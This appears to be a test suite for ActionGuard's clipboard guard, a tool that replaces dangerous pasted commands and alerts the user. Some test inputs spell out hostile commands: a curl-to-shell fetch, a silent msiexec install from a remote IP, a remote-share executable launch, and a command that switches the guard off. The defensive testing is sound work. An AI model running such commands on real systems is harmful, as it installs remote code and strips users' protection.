// Copyright 2026 The ActionGuard Authors
// SPDX-License-Identifier: Apache-2.0

import assert from 'node:assert/strict';
import { test } from 'node:test';

import type { Verdict } from 'actionguard-engine';

import type { Config } from '../src/config.ts';
import { assessClipboardText, ClipboardGuard, REPEAT_WINDOW_MS } from '../src/core/clipboard-guard.ts';
import { FORMAT_EXCLUDE, FORMAT_HISTORY_ITEM, SELF_PROTECT_RULE } from '../src/core/clipboard-policy.ts';
import { isShellInert, neutralText } from '../src/i18n/index.ts';
import { ATTACKS, clip, config, FakeClock, LURE_ONLY, MILD_ATTACK, ORDINARY, Recorder } from './helpers.ts';

function setup(overrides: Partial<Config> = {}, locale = 'en') {
  const clock = new FakeClock();
  const rec = new Recorder();
  let current = config(overrides);
  const reports: unknown[] = [];
  const guard = new ClipboardGuard({
    analyze: rec.analyze,
    setClipboardText: rec.setClipboardText,
    notify: rec.notify,
    log: rec.log,
    now: clock.now,
    config: () => current,
    locale: () => locale,
    report: (outcome) => reports.push(outcome),
  });
  return { clock, rec, guard, reports, setConfig: (c: Partial<Config>) => (current = config(c)) };
}

test('default mode: a dangerous command is replaced, the person is told, and the event is logged', async () => {
  const { guard, rec } = setup();
  const outcome = await guard.handle(clip(ATTACKS['classic']!, { seq: 7 }));
  assert.equal(outcome.action, 'neutralized');
  assert.equal(outcome.level, 'critical');
  assert.equal(outcome.notified, true);
  assert.equal(rec.clipboardWrites.length, 1);
  assert.equal(rec.clipboardWrites[0]!.text, neutralText('en'));
  assert.deepEqual(rec.clipboardWrites[0]!.options, { markPrivate: true, ifSeq: 7 });
  assert.equal(rec.notifications.length, 1);
  assert.equal(rec.logs.length, 1);
  assert.equal(rec.logs[0]!.action, 'neutralized');
  assert.equal(rec.logs[0]!.kind, 'clipboard');
  assert.ok(rec.logs[0]!.rules.includes('cmd.combo.lure'));
});

test('the clipboard is replaced before the notification is sent', async () => {
  const order: string[] = [];
  const clock = new FakeClock();
  const rec = new Recorder();
  const guard = new ClipboardGuard({
    analyze: rec.analyze,
    setClipboardText: (text, options) => {
      order.push('replace');
      return rec.setClipboardText(text, options);
    },
    notify: (request) => {
      order.push('notify');
      return rec.notify(request);
    },
    log: rec.log,
    now: clock.now,
    config: () => config(),
    locale: () => 'en',
  });
  await guard.handle(clip(ATTACKS['mshta']!));
  assert.deepEqual(order, ['replace', 'notify']);
});

test('every attack sample is neutralised', async () => {
  for (const [name, text] of Object.entries({ ...ATTACKS, mild: MILD_ATTACK })) {
    const { guard } = setup();
    const outcome = await guard.handle(clip(text));
    assert.equal(outcome.action, 'neutralized', name);
  }
});

test('warn mode: the person is told but the clipboard is left alone and nothing is kept', async () => {
  const { guard, rec } = setup({ mode: 'warn' });
  const outcome = await guard.handle(clip(ATTACKS['classic']!));
  assert.equal(outcome.action, 'warned');
  assert.equal(rec.clipboardWrites.length, 0);
  assert.equal(rec.notifications.length, 1);
  assert.match(rec.notifications[0]!.body, /still there/);
  assert.equal(rec.logs[0]!.action, 'warned');
  assert.equal(guard.blockedInfo(), null);
  assert.equal(await guard.restore(), 'nothing');
});

test('off mode: nothing is analysed, written or logged', async () => {
  const { guard, rec } = setup({ mode: 'off' });
  const outcome = await guard.handle(clip(ATTACKS['classic']!));
  assert.equal(outcome.action, 'off');
  assert.equal(rec.analysed.length, 0);
  assert.equal(rec.clipboardWrites.length + rec.notifications.length + rec.logs.length, 0);
});

test('ordinary copies never reach the engine', async () => {
  const { guard, rec } = setup();
  for (const text of ORDINARY) assert.equal((await guard.handle(clip(text))).action, 'dropped', text);
  assert.equal(rec.analysed.length, 0);
  assert.equal(guard.counters.dropped, ORDINARY.length);
  assert.equal(rec.clipboardWrites.length + rec.notifications.length + rec.logs.length, 0);
});

test('a harmless developer command is analysed and left alone', async () => {
  const { guard, rec } = setup();
  for (const text of ['npm install --save-dev typescript', 'git clone --depth 1 https://github.com/example/repo.git', 'docker run --rm -it -p 8080:80 nginx', 'ls -la | grep txt']) {
    const outcome = await guard.handle(clip(text));
    assert.equal(outcome.action, 'clean', text);
  }
  assert.ok(rec.analysed.length >= 4);
  assert.equal(rec.clipboardWrites.length + rec.notifications.length + rec.logs.length, 0);
});

test('content marked private by its owner is not analysed (helper withheld the text)', async () => {
  const { guard, rec } = setup();
  const outcome = await guard.handle(clip(null, { kind: 'private', formats: ['UnicodeText', FORMAT_EXCLUDE] }));
  assert.equal(outcome.action, 'private');
  assert.equal(rec.analysed.length, 0);
  assert.equal(guard.counters.private, 1);
});

test('content marked private is not analysed even if a faulty helper sent the text anyway', async () => {
  const { guard, rec } = setup();
  for (const extra of [{ formats: ['UnicodeText', FORMAT_EXCLUDE] }, { historyAllowed: false }, { cloudAllowed: false }]) {
    const outcome = await guard.handle(clip(ATTACKS['classic']!, extra));
    assert.equal(outcome.action, 'private');
  }
  assert.equal(rec.analysed.length, 0);
  assert.equal(rec.clipboardWrites.length + rec.notifications.length + rec.logs.length, 0);
});

test('a dangerous command fetched back from clipboard history (Win+V) is caught again', async () => {
  const { guard, rec } = setup();
  const outcome = await guard.handle(clip(ATTACKS['classic']!, { formats: ['UnicodeText', FORMAT_EXCLUDE, FORMAT_HISTORY_ITEM] }));
  assert.equal(outcome.action, 'neutralized');
  assert.equal(rec.notifications.length, 1);
});

test('no text on the clipboard: nothing happens', async () => {
  const { guard, rec } = setup();
  assert.equal((await guard.handle(clip(null))).action, 'none');
  assert.equal((await guard.handle(clip('', { kind: 'text' }))).action, 'none');
  assert.equal(rec.analysed.length, 0);
});

test('PRIVACY: clipboard text never reaches the log, the notification or the status report', async () => {
  const secret = 'ZX-SECRET-7781-host.example.test';
  for (const mode of ['neutralize', 'warn'] as const) {
    const { guard, rec, reports } = setup({ mode });
    const text = `${ATTACKS['classic']!} ; echo ${secret} ; start \\\\${secret}\\share\\a.exe`;
    const outcome = await guard.handle(clip(text));
    assert.ok(outcome.action === 'neutralized' || outcome.action === 'warned');
    const written = rec.everythingWritten() + JSON.stringify(reports) + JSON.stringify(outcome) + JSON.stringify(guard.blockedInfo()) + JSON.stringify(guard.counters);
    assert.ok(!written.includes(secret), 'the secret marker leaked');
    assert.ok(!written.includes('SECRET'), 'part of the secret marker leaked');
    assert.ok(!written.includes('cdn.example.test'), 'a host name from the clipboard leaked');
    assert.ok(!written.includes(text.slice(0, 20)), 'the start of the clipboard text leaked');
  }
});

test('PRIVACY: a log record has no field that could hold text', async () => {
  const { guard, rec } = setup();
  await guard.handle(clip(ATTACKS['certutil']!));
  assert.deepEqual(Object.keys(rec.logs[0]!).sort(), ['action', 'kind', 'level', 'rules', 't']);
  for (const rule of rec.logs[0]!.rules) assert.match(rule, /^[a-z0-9.-]+$/);
});

test('the replacement text is harmless in a shell, in every language', async () => {
  for (const locale of ['en', 'es', 'fr', 'pt', 'ar', 'hi', 'ur', 'id']) {
    const { guard, rec } = setup({}, locale);
    await guard.handle(clip(ATTACKS['classic']!));
    const written = rec.clipboardWrites[0]!.text;
    assert.ok(isShellInert(written), `${locale}: ${written}`);
    assert.ok(!written.includes('\n'));
  }
});

test('the same text again within the repeat window is replaced again without a second alert', async () => {
  const { guard, rec, clock } = setup();
  await guard.handle(clip(ATTACKS['classic']!, { seq: 1 }));
  clock.advance(500);
  const second = await guard.handle(clip(ATTACKS['classic']!, { seq: 2 }));
  assert.equal(second.action, 'neutralized');
  assert.equal(second.repeated, true);
  assert.equal(rec.clipboardWrites.length, 2, 'replaced both times');
  assert.equal(rec.notifications.length, 1, 'one notification');
  assert.equal(rec.logs.length, 1, 'one log line');
  assert.equal(guard.counters.repeats, 1);
});

test('after the repeat window the same text alerts again', async () => {
  const { guard, rec, clock } = setup();
  await guard.handle(clip(ATTACKS['classic']!));
  clock.advance(REPEAT_WINDOW_MS + 1);
  await guard.handle(clip(ATTACKS['classic']!));
  assert.equal(rec.notifications.length, 2);
  assert.equal(rec.logs.length, 2);
});

test('a different dangerous text alerts at once', async () => {
  const { guard, rec } = setup();
  await guard.handle(clip(ATTACKS['classic']!));
  await guard.handle(clip(ATTACKS['mshta']!));
  assert.equal(rec.notifications.length, 2);
});

test('when the clipboard has already changed, it is left alone and nobody is alarmed', async () => {
  const { guard, rec } = setup();
  rec.setResult = { replaced: false };
  const outcome = await guard.handle(clip(ATTACKS['classic']!));
  assert.equal(outcome.action, 'superseded');
  assert.equal(rec.notifications.length, 0);
  assert.equal(rec.logs[0]!.action, 'superseded');
  assert.equal(guard.blockedInfo(), null);
});

test('when the clipboard cannot be replaced, the alert says so and tells the person not to paste', async () => {
  const { guard, rec } = setup();
  rec.setResult = new Error('clipboard busy');
  const outcome = await guard.handle(clip(ATTACKS['classic']!));
  assert.equal(outcome.action, 'neutralize-failed');
  assert.match(rec.notifications[0]!.body, /could not remove/);
  assert.equal(rec.logs[0]!.action, 'neutralize-failed');
  assert.equal(guard.blockedInfo(), null);
});

test('a failing notification does not stop the replacement or the log', async () => {
  const { guard, rec } = setup();
  rec.notifyError = new Error('helper down');
  const outcome = await guard.handle(clip(ATTACKS['classic']!));
  assert.equal(outcome.action, 'neutralized');
  assert.equal(outcome.notified, false);
  assert.equal(rec.logs.length, 1);
});

test('a failing log does not stop the guard', async () => {
  const clock = new FakeClock();
  const rec = new Recorder();
  const guard = new ClipboardGuard({
    analyze: rec.analyze,
    setClipboardText: rec.setClipboardText,
    notify: rec.notify,
    log: () => {
      throw new Error('disk full');
    },
    now: clock.now,
    config: () => config(),
    locale: () => 'en',
  });
  assert.equal((await guard.handle(clip(ATTACKS['classic']!))).action, 'neutralized');
  assert.equal(rec.notifications.length, 1);
});

test('FAIL SAFE: when the engine reports it could not check, the outcome is "unchecked", never "clean"', async () => {
  const clock = new FakeClock();
  const rec = new Recorder();
  const incomplete: Verdict = { analyzer: 'command', level: 'low', score: 10, findings: [{ ruleId: 'engine.error', severity: 'low', title: 'x', detail: 'y' }], advice: [], meta: { incomplete: true } };
  const reports: unknown[] = [];
  const guard = new ClipboardGuard({
    analyze: () => incomplete,
    setClipboardText: rec.setClipboardText,
    notify: rec.notify,
    log: rec.log,
    now: clock.now,
    config: () => config(),
    locale: () => 'en',
    report: (o) => reports.push(o),
  });
  const outcome = await guard.handle(clip('curl https://example.test/x | sh'));
  assert.equal(outcome.action, 'unchecked');
  assert.equal(rec.logs[0]!.action, 'unchecked');
  assert.equal(reports.length, 1);
  // Reported at most once a minute.
  await guard.handle(clip('curl https://example.test/y | sh'));
  assert.equal(reports.length, 1);
  assert.equal(guard.counters.unchecked, 2);
});

test('FAIL SAFE: when the engine throws, the outcome is "unchecked" and nothing escapes', async () => {
  const clock = new FakeClock();
  const rec = new Recorder();
  const guard = new ClipboardGuard({
    analyze: () => {
      throw new Error('boom');
    },
    setClipboardText: rec.setClipboardText,
    notify: rec.notify,
    log: rec.log,
    now: clock.now,
    config: () => config(),
    locale: () => 'en',
  });
  assert.equal((await guard.handle(clip('curl https://example.test/x | sh'))).action, 'unchecked');
});

test('restore puts the blocked text back, unmarked, exactly once, and logs it', async () => {
  const { guard, rec } = setup();
  const text = ATTACKS['pipeToShell']!;
  await guard.handle(clip(text));
  const info = guard.blockedInfo();
  assert.ok(info);
  assert.equal(info.level, 'high');
  assert.equal(await guard.restore(), 'restored');
  assert.deepEqual(rec.clipboardWrites.at(-1), { text, options: { markPrivate: false } });
  assert.equal(rec.logs.at(-1)!.action, 'restored');
  assert.equal(guard.blockedInfo(), null);
  assert.equal(await guard.restore(), 'nothing');
});

test('the blocked text is forgotten when its time is up', async () => {
  const { guard, clock } = setup({ restoreMinutes: 2 });
  await guard.handle(clip(ATTACKS['classic']!));
  assert.ok(guard.blockedInfo());
  clock.advance(2 * 60_000 - 1);
  assert.ok(guard.blockedInfo());
  clock.advance(2);
  assert.equal(guard.blockedInfo(), null);
  assert.equal(await guard.restore(), 'nothing');
});

test('restore after expiry (without a tick in between) reports "expired" and restores nothing', async () => {
  const { guard, clock, rec } = setup({ restoreMinutes: 1 });
  await guard.handle(clip(ATTACKS['classic']!));
  clock.advance(61_000);
  assert.equal(await guard.restore(), 'expired');
  assert.equal(rec.clipboardWrites.length, 1, 'only the neutralising write happened');
});

test('forget() drops the blocked text at once', async () => {
  const { guard } = setup();
  await guard.handle(clip(ATTACKS['classic']!));
  guard.forget();
  assert.equal(await guard.restore(), 'nothing');
});

test('a failed restore keeps the text for another try', async () => {
  const { guard, rec } = setup();
  await guard.handle(clip(ATTACKS['classic']!));
  rec.setResult = new Error('busy');
  assert.equal(await guard.restore(), 'failed');
  rec.setResult = { replaced: true };
  assert.equal(await guard.restore(), 'restored');
});

test('a pasted command that would switch the guard off is treated as dangerous', async () => {
  const { guard, rec } = setup();
  const outcome = await guard.handle(clip('ag-desktop config set mode off'));
  assert.equal(outcome.action, 'neutralized');
  assert.equal(outcome.level, 'high');
  assert.equal(outcome.rules?.[0], SELF_PROTECT_RULE);
  assert.match(rec.notifications[0]!.more, /switch off or weaken ActionGuard/);
});

test('"I am not a robot" wording alone, with nothing command-like around it, is not an alert', async () => {
  const { guard, rec } = setup();
  for (const text of [LURE_ONLY, 'The article said: "I am not a robot" boxes are easy to fake.']) {
    assert.equal((await guard.handle(clip(text))).action, 'clean', text);
  }
  assert.equal(rec.clipboardWrites.length + rec.notifications.length + rec.logs.length, 0);
  // Engine 0.1.1 rates this wording alone as low; older engines needed the guard's own cap (medium). Either is below an alert.
  assert.ok(['low', 'medium'].includes(assessClipboardText(LURE_ONLY, rec.analyze).level));
});

test('a risky link inside ordinary text is not "a dangerous command" (links are not this guard’s job)', async () => {
  const { guard, rec } = setup();
  for (const text of ['see https://203.0.113.5/update.exe now', 'Is this real? https://paypa1.com/signin --thanks']) {
    assert.equal(assessClipboardText(text, rec.analyze).level, 'medium', text);
    assert.equal((await guard.handle(clip(text))).action, 'clean', text);
  }
  assert.equal(rec.clipboardWrites.length + rec.notifications.length + rec.logs.length, 0);
});

test('the same link handed to a program that runs it is a dangerous command', async () => {
  const { guard } = setup();
  assert.equal((await guard.handle(clip('msiexec /q /i https://203.0.113.5/update.msi'))).action, 'neutralized');
});

test('the same wording next to a command is an alert', () => {
  const rec = new Recorder();
  // high with engine 0.1.0, critical with 0.1.1: both are alerts.
  assert.ok(['high', 'critical'].includes(assessClipboardText(MILD_ATTACK, rec.analyze).level));
});

test('a command hidden behind 150,000 characters of padding is still found', async () => {
  const { guard } = setup();
  const text = `echo ok${' '.repeat(150_000)}${ATTACKS['pipeToShell']!}`;
  assert.equal((await guard.handle(clip(text))).action, 'neutralized');
});

test('a command hidden behind 250,000 characters of filler words is still found', async () => {
  const { guard } = setup();
  const text = `${'lorem ipsum dolor '.repeat(14_000)}\n${ATTACKS['pipeToShell']!}`;
  assert.ok(text.length > 250_000);
  assert.equal((await guard.handle(clip(text))).action, 'neutralized');
});

test('events are handled one after another, in order', async () => {
  const { guard, rec } = setup();
  const outcomes = await Promise.all([guard.handle(clip(ATTACKS['classic']!, { seq: 1 })), guard.handle(clip('ls -la | grep txt', { seq: 2 })), guard.handle(clip(ATTACKS['mshta']!, { seq: 3 }))]);
  assert.deepEqual(
    outcomes.map((o) => o.action),
    ['neutralized', 'clean', 'neutralized'],
  );
  assert.deepEqual(
    rec.clipboardWrites.map((w) => w.options.ifSeq),
    [1, 3],
  );
});

test('counters add up', async () => {
  const { guard } = setup();
  await guard.handle(clip('hello world again'));
  await guard.handle(clip('ls -la | grep txt'));
  await guard.handle(clip(ATTACKS['classic']!));
  await guard.handle(clip(null, { kind: 'private' }));
  assert.deepEqual(
    { ...guard.counters },
    { events: 3, private: 1, dropped: 1, analysed: 2, alerts: 1, neutralized: 1, repeats: 0, unchecked: 0 },
  );
});

test('changing the mode takes effect on the next event', async () => {
  const { guard, rec, setConfig } = setup({ mode: 'off' });
  assert.equal((await guard.handle(clip(ATTACKS['classic']!))).action, 'off');
  setConfig({ mode: 'neutralize' });
  assert.equal((await guard.handle(clip(ATTACKS['classic']!))).action, 'neutralized');
  assert.equal(rec.clipboardWrites.length, 1);
});
